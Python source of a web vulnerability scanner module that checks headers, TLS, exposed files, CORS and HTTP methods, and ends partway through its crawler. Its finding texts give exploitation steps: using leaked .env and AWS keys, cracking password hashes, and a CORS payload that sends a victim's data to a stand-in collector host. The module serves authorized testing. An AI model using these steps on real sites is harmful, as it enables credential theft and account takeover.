"""Website vulnerability hunter + app downloader ("webhunt").

One run maps an authorized website and reports real weaknesses as findings in
real time:

  * security headers, cookie flags, TLS/HTTPS, server version disclosure
  * exposed sensitive files (.git, .env, backups, logs, API docs...)
  * robots.txt / sitemap paths, directory listing, exposed admin/login panels
  * HTML comments, JavaScript secrets, API endpoints found in JS
  * form CSRF / cleartext password checks
  * reflected XSS, error-based SQL injection, open redirect, CORS, HTTP methods
  * finds downloadable app packages (.apk, .exe, .msi, .dmg, .ipa, .apks...)
    and, when download_apps=true, downloads and analyzes each one with the
    appscan engine (Android/PE/ELF analysis).

Params:
    url           target website (http:// or https://)
    depth         light | normal (default) | deep
    download_apps true/false - download and analyze discovered app packages
"""
import re
import socket
import ssl
from pathlib import Path
from urllib.parse import parse_qsl, unquote, urlencode, urljoin, urlparse, urlunparse

import httpx
from bs4 import BeautifulSoup

from .. import findings as findings_mod
from . import appscan_tool, secrets

UA = "Mozilla/5.0 (compatible; Homand-WebHunt/1.0; authorized security testing)"
MAX_REQUESTS = 300

SECURITY_HEADERS = [
    ("strict-transport-security", "HSTS (forces HTTPS)", "medium", "Add: Strict-Transport-Security: max-age=31536000; includeSubDomains"),
    ("content-security-policy", "Content-Security-Policy (blocks injected scripts)", "medium", "Define a strict CSP, e.g. default-src 'self'; script-src 'self'; object-src 'none'"),
    ("x-frame-options", "X-Frame-Options (stops clickjacking)", "low", "Add: X-Frame-Options: DENY (or CSP frame-ancestors 'none')"),
    ("x-content-type-options", "X-Content-Type-Options (stops MIME sniffing)", "low", "Add: X-Content-Type-Options: nosniff"),
    ("referrer-policy", "Referrer-Policy (stops URL leaks)", "low", "Add: Referrer-Policy: strict-origin-when-cross-origin"),
    ("permissions-policy", "Permissions-Policy (limits browser features)", "low", "Add: Permissions-Policy: geolocation=(), camera=(), microphone=()"),
]

# path -> (validator(text, headers), severity, title, cwe, description, how_to_use, impact, remediation)
def _v_nonempty(minlen=10):
    return lambda t, h: len(t.strip()) >= minlen


EXPOSED_FILES = [
    ("/.git/HEAD", lambda t, h: t.lstrip().startswith("ref:") or re.match(r"^[0-9a-f]{40}\s*$", t.strip() or ""),
     "high", "Exposed Git repository (.git/HEAD)", "CWE-527",
     "The web server serves the .git directory. Anyone can download the repository and read the full source history, secrets and credentials.",
     "Reconstruct the repo: run a tool like git-dumper (git-dumper https://target/.git ./repo-out) or fetch /.git/HEAD, /.git/config and the object files manually, then run: git log -p to read source and secrets.",
     "An attacker gets the full source code, commit history, database passwords, API keys and old vulnerabilities. They can also look for unpatched code paths that are still reachable.",
     "Block access to /.git in the web server config (location ~ /\\.git { deny all; }), deploy from exports/CI artifacts instead of git clones, and rotate any secret committed to the repo."),
    ("/.git/config", lambda t, h: "[core]" in t and "repositoryformatversion" in t,
     "high", "Exposed Git repository (.git/config)", "CWE-527",
     "The Git configuration file is public. It shows remotes and may contain embedded credentials (user/password in the remote URL).",
     "Read the config (curl https://target/.git/config) and check the [remote] URL for credentials. Combine with /.git/HEAD to dump the repository with git-dumper.",
     "An attacker can clone the source code, find secrets and learn the internal repository host names.",
     "Deny access to /.git and remove credentials from remote URLs."),
    ("/.env", lambda t, h: bool(re.search(r"^[A-Z][A-Z0-9_]{2,}\s*=", t, re.M)) and "<html" not in t[:200].lower(),
     "critical", "Exposed environment file (.env)", "CWE-538",
     "The .env file (environment variables: database passwords, API keys, app secrets) is downloadable from the web root.",
     "Read it: curl https://target/.env. Copy the values and verify what they unlock (in scope only): try the database credentials (for example psql/mysql client), call the API with the leaked API keys, or use the APP_KEY to sign cookies/session tokens.",
     "An attacker gets database access, third-party API keys (payments, email, cloud) and the app secret key (which often allows forging sessions or decrypting stored data). Full account takeover is common.",
     "Remove the .env from the web root, deny access to dotfiles, rotate every leaked secret immediately and move secrets to the server environment or a vault."),
    ("/.env.local", lambda t, h: bool(re.search(r"^[A-Z][A-Z0-9_]{2,}\s*=", t, re.M)) and "<html" not in t[:200].lower(),
     "critical", "Exposed environment file (.env.local)", "CWE-538",
     "A local environment file with secrets is publicly downloadable.",
     "Read it: curl https://target/.env.local and test the leaked credentials/services within scope.",
     "An attacker gets database access, API keys and the application secret key.",
     "Remove the file from the web root and rotate all leaked secrets."),
    ("/.svn/entries", lambda t, h: t.strip().startswith(("10", "9", "8", "7", "dir", "12")) and len(t.strip()) > 5,
     "medium", "Exposed Subversion metadata (.svn/entries)", "CWE-538",
     "The .svn directory is served, which can leak source code and old file versions.",
     "Download .svn/entries and the object files (tools like svn-extractor) to reconstruct source files.",
     "An attacker can recover source code and secrets.",
     "Block .svn access in the web server and deploy from exports."),
    ("/.DS_Store", lambda t, h: "Bud1" in t or "DSDB" in t,
     "low", "Exposed macOS metadata file (.DS_Store)", "CWE-538",
     "A .DS_Store file is public. It lists the folder contents, revealing files and directories that are not linked from the site.",
     "Download /.DS_Store and parse it (strings .DS_Store or ds_store python package) to list file names in that directory, then request the interesting files.",
     "An attacker discovers hidden files and backup files that lead to source code or secrets.",
     "Block .DS_Store and backup files in the web server, and add them to the deployment ignore list."),
    ("/phpinfo.php", lambda t, h: "phpinfo()" in t or ("PHP Version" in t and "php.ini" in t),
     "high", "Exposed phpinfo() page", "CWE-200",
     "A phpinfo() page is publicly reachable. It exposes PHP version, loaded modules, absolute paths, environment variables and sometimes secrets.",
     "Open https://target/phpinfo.php and note the PHP version (match it to CVEs), document root, loaded modules and any credentials in environment variables. Use the path disclosure to target file reads/LFI.",
     "An attacker learns the exact software versions, server paths (helps LFI/RCE), and sometimes API keys from environment variables.",
     "Delete phpinfo.php from production, disable display_errors and keep server diagnostics behind authentication."),
    ("/server-status", lambda t, h: "Apache Server Status" in t,
     "medium", "Apache server-status page exposed", "CWE-200",
     "The Apache mod_status page is public. It shows current requests, client IPs, URLs and server load.",
     "Open https://target/server-status (add ?auto if updates stop). Read active requests for internal URLs, admin panels and client IPs.",
     "An attacker learns internal URLs being used by staff and clients, and can time attacks (for example against the admin panel) when traffic is low.",
     "Require localhost/auth for /server-status in the Apache config."),
    ("/server-info", lambda t, h: "Apache Server Information" in t,
     "medium", "Apache server-info page exposed", "CWE-200",
     "The server configuration summary page is public.",
     "Open https://target/server-info to read loaded modules and configuration details.",
     "An attacker learns the exact module list and configuration to pick the right exploit.",
     "Restrict /server-info to localhost or admin IPs."),
    ("/backup.zip", lambda t, h: "zip" in h.get("content-type", "").lower() and len(t) > 20,
     "high", "Public backup archive (backup.zip)", "CWE-530",
     "A downloadable backup archive is exposed. Backups usually contain the database dump, source code and configuration files.",
     "Download it: curl -O https://target/backup.zip && unzip -l backup.zip. Read config files and SQL dumps for credentials, user password hashes and API keys.",
     "An attacker gets a full copy of the source and/or database (user data, hashes, secrets), which leads to account takeover.",
     "Remove backup files from the web root, store backups outside it and restrict access."),
    ("/backup.sql", lambda t, h: "INSERT INTO" in t or "MySQL dump" in t or "PostgreSQL database dump" in t,
     "critical", "Public database dump (backup.sql)", "CWE-530",
     "A SQL database dump is downloadable. It contains table structures and rows (users, password hashes, personal data).",
     "Download it: curl https://target/backup.sql | head. Extract users and hashes (INSERT INTO users ...) and crack the hashes with the HOMAND Hash Cracker (cracker tool) using a wordlist. Reuse working passwords on the login page within scope.",
     "An attacker gets the whole database and can crack weak password hashes, then log in as users or admins (account takeover, data breach).",
     "Remove the dump from the web root, rotate all database credentials and force a password reset for affected users."),
    ("/.htpasswd", lambda t, h: ":" in t and ("$apr1$" in t or "$2y$" in t or "$2a$" in t or "{SHA}" in t),
     "high", "Exposed .htpasswd file (password hashes)", "CWE-538",
     "The .htpasswd file with HTTP auth users and hashes is public.",
     "Download it (curl https://target/.htpasswd) and crack the hashes (hashcat -m 1600 for apr1, -m 3200 for bcrypt) with the HOMAND Hash Cracker. Use the recovered password on the protected area.",
     "An attacker can crack weak passwords offline and log in to the protected area.",
     "Deny access to .ht* files and use strong bcrypt/argon2 hashes."),
    ("/wp-config.php.bak", lambda t, h: "DB_PASSWORD" in t or "DB_NAME" in t,
     "critical", "WordPress config backup exposed (wp-config.php.bak)", "CWE-530",
     "A backup copy of wp-config.php is public. It contains database credentials and WordPress salts.",
     "Download it: curl https://target/wp-config.php.bak. Use DB_USER/DB_PASSWORD/DB_HOST to connect to MySQL (in scope only). With the WordPress salts you can forge auth cookies (if the keys are valid).",
     "An attacker gets database access (all users, password hashes, plugin data) and can forge WordPress session cookies.",
     "Delete backup files, block *.bak in the web server, rotate the database password and change the WordPress salts."),
    ("/config.php.bak", lambda t, h: ("<?php" in t or "<?php" in t.lower() or "password" in t.lower()) and "<html" not in t[:200].lower(),
     "high", "PHP config backup exposed (config.php.bak)", "CWE-530",
     "A backup of a PHP configuration file is downloadable. It usually holds database credentials and API keys.",
     "Download it: curl https://target/config.php.bak. Extract database credentials and API keys and verify their impact within scope.",
     "An attacker gets database and API credentials, leading to data theft and account takeover.",
     "Remove backup files from the web root and rotate the leaked credentials."),
    ("/.aws/credentials", lambda t, h: "[default]" in t and "aws_access_key_id" in t,
     "critical", "Exposed AWS credentials file (.aws/credentials)", "CWE-538",
     "AWS access keys are publicly downloadable.",
     "Download it: curl https://target/.aws/credentials. Then (only with explicit written scope) run: AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... aws sts get-caller-identity to see which account/role the key belongs to.",
     "An attacker can access the cloud account: read S3 buckets, launch resources, escalate to administrator, exfiltrate data (large cloud breach).",
     "Deactivate the leaked keys in AWS IAM immediately, review CloudTrail for misuse, and never store credentials on web servers."),
    ("/docker-compose.yml", lambda t, h: "services:" in t and "<html" not in t[:200].lower(),
     "medium", "Docker Compose file exposed (docker-compose.yml)", "CWE-200",
     "The deployment file is public. It shows service names, images, ports, volumes and sometimes plaintext environment variables (passwords).",
     "Read it and note the image versions (match to CVEs), exposed ports and any passwords in environment: blocks.",
     "An attacker learns the internal architecture and may get credentials directly from the file.",
     "Remove deployment files from the web root and move secrets to environment files outside the served directory."),
    ("/Dockerfile", lambda t, h: bool(re.match(r"^\s*FROM\s+\S+", t or "", re.M)) and "<html" not in t[:200].lower(),
     "low", "Dockerfile exposed", "CWE-200",
     "The Dockerfile is public. It shows the base image, installed packages, build steps and sometimes secrets copied in during build.",
     "Read it to learn the stack and versions (base image CVEs) and any credentials left by COPY or ENV.",
     "An attacker picks the matching exploits for the outdated base image/packages.",
     "Remove the Dockerfile from the served directory."),
    ("/swagger.json", lambda t, h: '"swagger"' in t[:400] or '"openapi"' in t[:400],
     "medium", "API documentation exposed (swagger.json)", "CWE-200",
     "The API documentation is public. It lists every endpoint, parameter and model, which is a map for testing the API.",
     "Download the JSON, import it into Postman/Insomnia or swagger-ui, and test each endpoint for missing authentication, IDOR (change IDs), mass assignment and injection.",
     "An attacker gets a complete map of the API and hidden/admin endpoints, making targeted attacks fast.",
     "Protect API docs behind authentication in production and review every listed endpoint for authorization."),
    ("/openapi.json", lambda t, h: '"openapi"' in t[:400] or '"swagger"' in t[:400],
     "medium", "API documentation exposed (openapi.json)", "CWE-200",
     "The OpenAPI specification is public, listing all endpoints and models.",
     "Import it into Postman or swagger-ui and test each endpoint for broken authentication, IDOR and injection.",
     "An attacker gets a full API map including internal/admin endpoints.",
     "Restrict API docs to authenticated users in production."),
    ("/actuator/env", lambda t, h: '"propertySources"' in t[:400] or '"activeProfiles"' in t[:400],
     "high", "Spring Boot Actuator environment exposed (/actuator/env)", "CWE-200",
     "The Spring Boot Actuator endpoint exposes configuration properties and environment variables, sometimes including database passwords and API keys.",
     "Open /actuator/env (and /actuator/heapdump, /actuator/beans, /actuator/mappings if reachable). Search the JSON for password, secret, key, token. Actuator endpoints can also expose /actuator/gateway/routes or /actuator/loggers for RCE in some versions.",
     "An attacker gets credentials and internal configuration, and in some versions can reach remote code execution through Actuator.",
     "Disable or secure Actuator endpoints (management.endpoints.web.exposure.include=health,info and require authentication)."),
]

ADMIN_PATHS = ["/admin", "/admin/login", "/login", "/administrator", "/wp-login.php", "/phpmyadmin", "/dashboard", "/admin.php"]
LOGIN_HINTS = re.compile(r"(?i)(type\s*=\s*[\"']password[\"']|login|sign\s*in|admin\s*panel)")

APP_EXT_RE = re.compile(r"(?i)https?://[^\s\"'<>\\)]+\.(?:apk|xapk|apks|exe|msi|dmg|ipa|deb|rpm|jar)\b|"
                        r"[\"'(=]\s*([A-Za-z0-9_./?=&%\-\s]+?\.(?:apk|xapk|apks|exe|msi|dmg|ipa|deb|rpm|jar))(?=[\"')>\s]|$)")
SQL_ERR_RE = re.compile(
    r"(?i)(You have an error in your SQL syntax|Warning:\s*mysql|mysql_fetch_|mysqli_|pg_query\(\)|"
    r"PostgreSQL.*ERROR|SQLite3?::|unclosed quotation mark after the character string|"
    r"ORA-\d{5}|ODBC.*Driver|SQLSTATE\[|syntax error at or near|quoted string not properly terminated|"
    r"System\.Data\.OleDb\.OleDbException|Microsoft OLE DB Provider for ODBC)")
REDIRECT_PARAMS = {"redirect", "url", "next", "return", "returnurl", "redirect_uri", "continue", "dest", "destination", "to", "goto", "target", "r", "u"}
COMMENT_HINTS = re.compile(r"(?i)(password|passwd|secret|api[_-]?key|token|todo|fixme|debug|internal|backup|admin|private|deprecated|dev\s+only)")
JS_SECRET_KEYS = re.compile(r"(?i)(api[_-]?key|secret|token|password|passwd|access[_-]?key|private[_-]?key)\s*[:=]\s*['\"][^'\"]{8,}['\"]")
JS_ENDPOINT_RE = re.compile(r"['\"`](/api/[A-Za-z0-9_./\-]{2,80}|/v[0-9]/[A-Za-z0-9_./\-]{2,80})['\"`]")


def _truthy(v):
    if isinstance(v, bool):
        return v
    return str(v or "").strip().lower() in ("1", "true", "yes", "on")


def _norm_url(url):
    url = str(url or "").strip()
    if not url:
        return ""
    if not url.lower().startswith(("http://", "https://")):
        url = "https://" + url
    return url


def _base_target(url):
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}"


def _replace_param(url, name, value):
    p = urlparse(url)
    qs = parse_qsl(p.query, keep_blank_values=True)
    qs = [(k, value if k == name else v) for k, v in qs]
    return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(qs), ""))


def _short(text, n=500):
    text = str(text or "").strip()
    return text if len(text) <= n else text[:n] + " ...[shortened]"


class Hunt:
    def __init__(self, jid, job, tasks, base_url, depth, download_apps):
        self.jid, self.job, self.tasks = jid, job, tasks
        self.url = base_url
        self.base = _base_target(base_url)
        self.host = urlparse(base_url).netloc.lower()
        self.depth = depth
        self.download_apps = download_apps
        self.client = httpx.Client(follow_redirects=True, timeout=12, verify=False,
                                   headers={"User-Agent": UA})
        self.requests = 0
        self.found = []
        self._header_keys = set()
        self._banner_keys = set()
        self._cookie_keys = set()

    def log(self, text):
        self.tasks.log(self.jid, text)

    def add(self, **kw):
        kw.setdefault("target", self.url)
        kw.setdefault("tool", "webhunt")
        kw.setdefault("category", "Web Application")
        f = findings_mod.emit_finding(self.jid, self.job, self.tasks, kw, target=self.url, tool="webhunt")
        if f:
            self.found.append(f)
        return f

    def cancelled(self):
        return bool((self.job or {}).get("cancel")) or self.requests > MAX_REQUESTS

    def get(self, url, method="GET", **kw):
        if self.cancelled():
            return None
        self.requests += 1
        try:
            return self.client.request(method, url, **kw)
        except Exception as e:  # noqa
            self.log(f"[!] Request failed: {method} {url} ({e})\n")
            return None

    def same_host(self, url):
        try:
            return urlparse(url).netloc.lower() == self.host
        except Exception:  # noqa
            return False

    # ------------------------------------------------------------ checks
    def check_headers(self, url, r, page_title=""):
        h = {k.lower(): v for k, v in r.headers.items()}
        missing = [(key, desc, sev, fix) for key, desc, sev, fix in SECURITY_HEADERS if key not in h]
        hkey = tuple(m[0] for m in missing)
        if missing and hkey not in self._header_keys:
            self._header_keys.add(hkey)
            high = [m for m in missing if m[2] == "medium"]
            sev = "medium" if high else "low"
            self.add(title="Missing HTTP security headers", severity=sev, category="Security Configuration", cwe="CWE-693",
                     location=url,
                     description="The response is missing security headers that make browser attacks harder: "
                                 + ", ".join(m[1] for m in missing) + ".",
                     evidence="Missing headers: " + ", ".join(m[0] for m in missing) + "\nPresent security headers: "
                              + (", ".join(k for k, *_ in SECURITY_HEADERS if k in h) or "none"),
                     how_to_use=f"Confirm with: curl -sI {url} and look for the headers. Test the impact: "
                                + ("iframe the site in a test page to show clickjacking risk; " if any(m[0] == "x-frame-options" for m in missing) else "")
                                + ("inject a script in a reflected input (if any) to show missing CSP; " if any(m[0] == "content-security-policy" for m in missing) else "")
                                + "then re-check with securityheaders.com or Mozilla Observatory.",
                     impact="Without these headers, attackers get extra options: framing the site for clickjacking, running injected scripts more easily (no CSP), leaking URLs to third parties (Referrer-Policy), or downgrading requests to HTTP (no HSTS on HTTPS sites).",
                     remediation="Add the headers in the web server / framework config:\n" + "\n".join(m[3] for m in missing))
        srv = h.get("server", "")
        xpb = h.get("x-powered-by", "")
        asp = h.get("x-aspnet-version", "")
        banner = []
        if srv and re.search(r"\d+(\.\d+)+", srv):
            banner.append(f"Server: {srv}")
        if xpb:
            banner.append(f"X-Powered-By: {xpb}")
        if asp:
            banner.append(f"X-AspNet-Version: {asp}")
        bkey = tuple(banner)
        if banner and bkey not in self._banner_keys:
            self._banner_keys.add(bkey)
            self.add(title="Server software and version disclosed in headers", severity="low", category="Information Disclosure",
                     cwe="CWE-200", location=url,
                     description="Response headers reveal the exact server/framework software and version. Attackers match the version with public CVEs.",
                     evidence="\n".join(banner),
                     how_to_use=f"Run: curl -sI {url}. Note the version (for example PHP 7.4.3 or nginx 1.18.0). Search for exploits: searchsploit '<product> <version>' (HOMAND searchsploit tool) and check CVE databases. Then test the matching weakness only if it is in scope (for example an outdated PHP/nginx path traversal or misconfiguration).",
                     impact="An attacker skips guessing and directly targets known vulnerabilities for that exact version.",
                     remediation="Hide version banners (server_tokens off; expose_php = Off; remove X-Powered-By) and keep the software patched.")
        # cookies
        cookies = r.headers.get_list("set-cookie") if hasattr(r.headers, "get_list") else [r.headers.get("set-cookie", "")]
        cookie_issues = []
        for c in cookies:
            if not c:
                continue
            name = c.split("=", 1)[0].strip()
            low = c.lower()
            miss = []
            if url.startswith("https://") and "secure" not in low:
                miss.append("Secure")
            if "httponly" not in low:
                miss.append("HttpOnly")
            if "samesite" not in low:
                miss.append("SameSite")
            if miss:
                cookie_issues.append(f"{name}: missing {', '.join(miss)}")
        ckey = tuple(cookie_issues)
        if cookie_issues and ckey not in self._cookie_keys:
            self._cookie_keys.add(ckey)
            self.add(title="Cookie set without security flags", severity="medium", category="Security Configuration", cwe="CWE-614",
                     location=url,
                     description="A cookie is set without Secure, HttpOnly and/or SameSite. HttpOnly blocks JavaScript from reading it (XSS session theft), Secure blocks sending it over HTTP, and SameSite reduces CSRF.",
                     evidence="\n".join(cookie_issues[:8]),
                     how_to_use=f"Check the Set-Cookie header: curl -sI {url} | grep -i set-cookie. On a browser test: open DevTools -> Console and run document.cookie (HttpOnly cookies are hidden). If the site has any XSS (see XSS findings) a stolen non-HttpOnly cookie lets the attacker log in as the user; with no SameSite, cross-site forms can send the cookie (CSRF).",
                     impact="An attacker can steal session cookies through XSS or network sniffing and take over user sessions, or reuse cookies in cross-site requests (CSRF).",
                     remediation="Set cookies with: Secure; HttpOnly; SameSite=Lax (or Strict). Use __Host- prefix for important cookies.")

    def check_tls(self, url, r):
        if url.startswith("http://"):
            final = str(r.url)
            if final.startswith("https://"):
                self.log("[+] HTTP redirects to HTTPS.\n")
            else:
                self.add(title="Website served over plain HTTP", severity="medium", category="Network Security", cwe="CWE-319",
                         location=url,
                         description="The site is reachable over unencrypted HTTP and does not redirect to HTTPS. Traffic (passwords, cookies, tokens) can be read and changed on the network.",
                         evidence=f"GET {url} -> HTTP {r.status_code}, no redirect to https://",
                         how_to_use=f"On a network you control (or a test proxy like mitmproxy -p 8080), open {url} on a test device and watch the HTTP requests in clear text. Modify a response (for example a script or a login form result) to show content injection. On public Wi-Fi an attacker does the same (ARP spoofing or evil twin).",
                         impact="An attacker on the same network can steal credentials/session tokens and inject malicious content into pages (malware, fake login forms).",
                         remediation="Redirect all HTTP traffic to HTTPS (301), enable HSTS and move all resources to https://.")
            return
        p = urlparse(url)
        try:
            ctx = ssl.create_default_context()
            with socket.create_connection((p.hostname, p.port or 443), timeout=8) as sock:
                with ctx.wrap_socket(sock, server_hostname=p.hostname) as ss:
                    ver = ss.version() or ""
                    self.log(f"[+] TLS: {ver} with a trusted certificate.\n")
                    if ver in ("TLSv1", "TLSv1.1", "SSLv3", "SSLv2"):
                        self.add(title=f"Outdated TLS protocol accepted ({ver})", severity="medium", category="Network Security",
                                 cwe="CWE-326", location=url,
                                 description=f"The server negotiates the obsolete {ver} protocol, which has known cryptographic weaknesses.",
                                 evidence=f"Negotiated protocol: {ver}",
                                 how_to_use=f"Confirm with: openssl s_client -connect {p.hostname}:{p.port or 443} -{ver.lower().replace('v', '')} (for example -tls1_1). Intercept the connection with mitmproxy or Wireshark to capture decrypted traffic and show how weak it is.",
                                 impact="An attacker on the network can downgrade and decrypt or modify traffic.",
                                 remediation="Disable TLS 1.0/1.1 and SSLv3; allow only TLS 1.2 and TLS 1.3 with modern cipher suites.")
        except ssl.SSLCertVerificationError as e:
            self.log(f"[!] Certificate verification failed: {e}\n")
            self.add(title="Invalid or untrusted TLS certificate", severity="medium", category="Network Security", cwe="CWE-295",
                     location=url,
                     description="The HTTPS certificate is not trusted by standard clients (self-signed, expired, wrong host name or incomplete chain). Users are trained to click through the warning, which attackers can exploit.",
                     evidence=f"TLS verification error: {_short(str(e), 300)}",
                     how_to_use=f"Run: openssl s_client -connect {p.hostname}:{p.port or 443} -servername {p.hostname} and read 'Verify return code' and the certificate dates/subject. A man-in-the-middle needs the same ability to present a different certificate: with an untrusted cert, users accept a proxy like mitmproxy and an attacker on the same network can decrypt and change all HTTPS traffic.",
                     impact="Users accept man-in-the-middle attacks (fake certificate) and an attacker can read or change passwords and sessions.",
                     remediation="Use a valid CA-issued certificate (Let's Encrypt is free), renew before expiry, include the full chain and redirect HTTP to HTTPS with HSTS.")
        except Exception as e:  # noqa
            self.log(f"[!] TLS check failed: {e}\n")

    def check_exposed(self, base):
        paths = EXPOSED_FILES if self.depth != "light" else [e for e in EXPOSED_FILES if e[2] in ("critical", "high")]
        for path, validator, sev, title, cwe, desc, how, impact, fix in paths:
            if self.cancelled():
                return
            url = base + path
            r = self.get(url)
            if r is None or r.status_code != 200 or not r.content:
                continue
            ctype = r.headers.get("content-type", "")
            if ctype.startswith("text/html") and "<html" in r.text[:300].lower() and path not in ("/phpinfo.php", "/server-status", "/server-info", "/.env"):
                continue
            try:
                ok = validator(r.text, {k.lower(): v for k, v in r.headers.items()})
            except Exception:  # noqa
                ok = False
            if ok:
                self.log(f"[!] Exposed file confirmed: {path}\n")
                self.add(title=title, severity=sev, category="Information Disclosure", cwe=cwe,
                         location=url, description=desc,
                         evidence=f"GET {url} -> 200, content-type: {ctype}\n" + _short(r.text, 400),
                         how_to_use=how, impact=impact, remediation=fix)

    def check_robots(self, base):
        seen_paths = []
        for path in ("/robots.txt", "/sitemap.xml"):
            r = self.get(base + path)
            if r is None or r.status_code != 200 or "<html" in r.text[:300].lower():
                continue
            txt = r.text[:20000]
            if path == "/robots.txt" and "user-agent" in txt.lower():
                paths = re.findall(r"(?im)^\s*(?:Disallow|Allow)\s*:\s*(\S+)", txt)
                paths = [p for p in paths if p and p != "/" and len(p) > 1]
                self.log(f"[*] robots.txt lists {len(paths)} path(s): {', '.join(paths[:10])}\n")
                for p in paths:
                    if any(k in p.lower() for k in ("admin", "backup", "private", "secret", "internal", "config", "db", "sql", "api", "hidden", "old", "test")):
                        seen_paths.append(p)
                if seen_paths:
                    self.add(title="robots.txt points to sensitive paths", severity="low", category="Information Disclosure",
                             cwe="CWE-200", location=base + "/robots.txt",
                             description="robots.txt (public by design) lists paths that look sensitive. Attackers read it first to find admin panels, backups and hidden directories.",
                             evidence="Disallowed paths of interest: " + ", ".join(seen_paths[:12]),
                             how_to_use=f"Read {base}/robots.txt, pick the interesting paths and request them directly (curl -i {base}<path>). Check each for missing auth, directory listing or login pages.",
                             impact="An attacker finds hidden admin/backup/API paths quickly without brute force.",
                             remediation="Do not rely on robots.txt for security; protect those paths with authentication and remove old backups.")
            if path == "/sitemap.xml":
                locs = re.findall(r"<loc>\s*([^<\s]+)\s*</loc>", txt)
                self.log(f"[*] sitemap.xml lists {len(locs)} URL(s)\n")
        return seen_paths

    def check_cors(self, url):
        origin = "https://homand.invalid"
        r = self.get(url, headers={"Origin": origin})
        if r is None:
            return
        acao = r.headers.get("access-control-allow-origin", "")
        acac = r.headers.get("access-control-allow-credentials", "").lower()
        if acao == "*" and acac != "true":
            self.add(title="Wildcard CORS policy (Access-Control-Allow-Origin: *)", severity="low", category="Security Configuration",
                     cwe="CWE-942", location=url,
                     description="The server returns Access-Control-Allow-Origin: * so any website can read its public responses. Serious only when the response contains private data or the API relies on IP/cookie trust.",
                     evidence=f"Request with Origin: {origin} -> Access-Control-Allow-Origin: {acao}",
                     how_to_use=f"Send: curl -s -i -H 'Origin: https://evil.example' {url} | grep -i access-control. Check whether any endpoint returns user-specific data with * (for example /api/me, /api/users). A malicious page can read that JSON cross-origin.",
                     impact="If private data is reachable without cookies, any website can read it for a logged-in user; otherwise the risk is low.",
                     remediation="Allow only your own origins in Access-Control-Allow-Origin (exact list), never combine * with credentials.")
        elif acao == origin and acac == "true":
            self.add(title="CORS reflects any origin with credentials (critical misconfiguration)", severity="high", category="Security Configuration",
                     cwe="CWE-942", location=url,
                     description="The server reflects the request Origin into Access-Control-Allow-Origin AND allows credentials. Any website can make authenticated cross-origin requests on behalf of a logged-in user and read the response.",
                     evidence=f"Request with Origin: {origin} -> Access-Control-Allow-Origin: {acao}, Access-Control-Allow-Credentials: true",
                     how_to_use=f"Confirm: curl -s -i -H 'Origin: https://evil.example' {url} | grep -i access-control. Then create an HTML page on your test server that runs: fetch('{url}', {{credentials:'include'}}).then(r=>r.text()).then(t=>fetch('https://your-collector/?d='+btoa(t))). Open it while logged in to the target (authorized test) and show stolen data.",
                     impact="An attacker's website can read the logged-in user's private data (profile, tokens, messages) and perform actions as that user — full account takeover.",
                     remediation="Use a strict allow-list of origins, never reflect arbitrary Origin headers, and never set Access-Control-Allow-Credentials: true with a reflected origin.")
        elif acao == origin:
            self.add(title="CORS reflects arbitrary origin", severity="medium", category="Security Configuration",
                     cwe="CWE-942", location=url,
                     description="The server reflects any Origin in Access-Control-Allow-Origin. Any website can read responses from this endpoint cross-origin (without cookies).",
                     evidence=f"Request with Origin: {origin} -> Access-Control-Allow-Origin: {acao}",
                     how_to_use=f"Confirm: curl -s -i -H 'Origin: https://evil.example' {url} | grep -i access-control. From a test page on another origin call fetch('{url}').then(r=>r.text()) and read the data. Check whether any endpoint returns private data without needing cookies.",
                     impact="An attacker can read responses (including sensitive data returned by the URL) from any website the victim visits.",
                     remediation="Use an explicit allow-list of trusted origins.")

    def check_methods(self, url):
        r = self.get(url, method="OPTIONS")
        if r is not None:
            allow = r.headers.get("allow", "")
            risky = [m for m in ("PUT", "DELETE", "TRACE", "CONNECT", "PATCH") if m in allow.upper()]
            if risky:
                self.add(title="Potentially risky HTTP methods allowed", severity="low", category="Security Configuration",
                         cwe="CWE-650", location=url,
                         description=f"OPTIONS reports that the server allows {', '.join(risky)} on this URL. If authorization is weak, a client can modify or delete content directly.",
                         evidence=f"OPTIONS {url} -> Allow: {allow}",
                         how_to_use=f"Verify with: curl -i -X OPTIONS {url}. Test PUT with a harmless body: curl -i -X PUT {url} -d 'homand-test' (on your own asset only) and check if the file is created; test DELETE on a test resource, not real data.",
                         impact="An attacker may upload or replace files (web shell) or delete data if those methods are not properly authenticated.",
                         remediation="Disable methods the application does not use (LimitExcept in Apache, or not allowed in the framework router) and require auth for write methods.")
        r2 = self.get(url, method="TRACE")
        if r2 is not None and r2.status_code == 200:
            self.add(title="HTTP TRACE method enabled", severity="low", category="Security Configuration",
                     cwe="CWE-650", location=url,
                     description="The server answers TRACE by echoing the request. Combined with XSS it can be used for Cross-Site Tracing (cookie theft in old browsers).",
                     evidence=f"TRACE {url} -> 200",
                     how_to_use=f"Run: curl -i -X TRACE {url}. Note that the request is echoed back.",
                     impact="In older browsers TRACE helps steal HttpOnly cookies through XST; in modern setups the risk is low.",
                     remediation="Disable TRACE in the web server (Apache: TraceEnable off).")

    # ------------------------------------------------------------ crawl + discovery
    def crawl(self, start_url, max_pages):
        seen = set()
        queue = [start_url]
        pages = {}
        forms = []
        js_urls = []
        app_links = []
        comments = []
        self.param_urls = []
        disabled_note = ""
        pages_done = 0
        while queue and pages_done < max_pages and not self.cancelled():
            url = queue.pop(0)
            key = url.split("#")[0]
            if key in seen:
                continue
            seen.add(key)
            r = self.get(url)
            if r is None:
                continue
            ctype = r.headers.get("content-type", "").lower()
            final_url = str(r.url)
            if "html" not in ctype and "xml" not in ctype:
                continue
            pages[final_url] = r
            pages_done += 1
            html = r.text[:2_500_000]
            soup = BeautifulSoup(html, "html.parser")
            title = (soup.title.string or "").strip() if soup.title and soup.title.string else ""
            self.log(f"[*] Page {r.status_code}: {final_url}" + (f"  ({title[:60]})" if title else "") + "\n")
            if re.search(r"(?i)<title>\s*Index of /", html[:2000]):
                self.add(title="Directory listing enabled", severity="medium", category="Security Configuration",
                         cwe="CWE-548", location=final_url,
                         description="The web server lists the files of this directory. Anyone can browse files that are not linked from the site (backups, source, uploads).",
                         evidence=_short(title or html[:200], 200),
                         how_to_use=f"Open {final_url} and browse listed folders (especially /uploads, /backup, /assets, /files). Download interesting files (source, config, SQL, logs) and read them.",
                         impact="An attacker finds and downloads source code, backups, uploaded private files and secrets that should never be public.",
                         remediation="Disable autoindex (Apache: Options -Indexes; nginx: autoindex off) and add index files or deny access to data directories.")
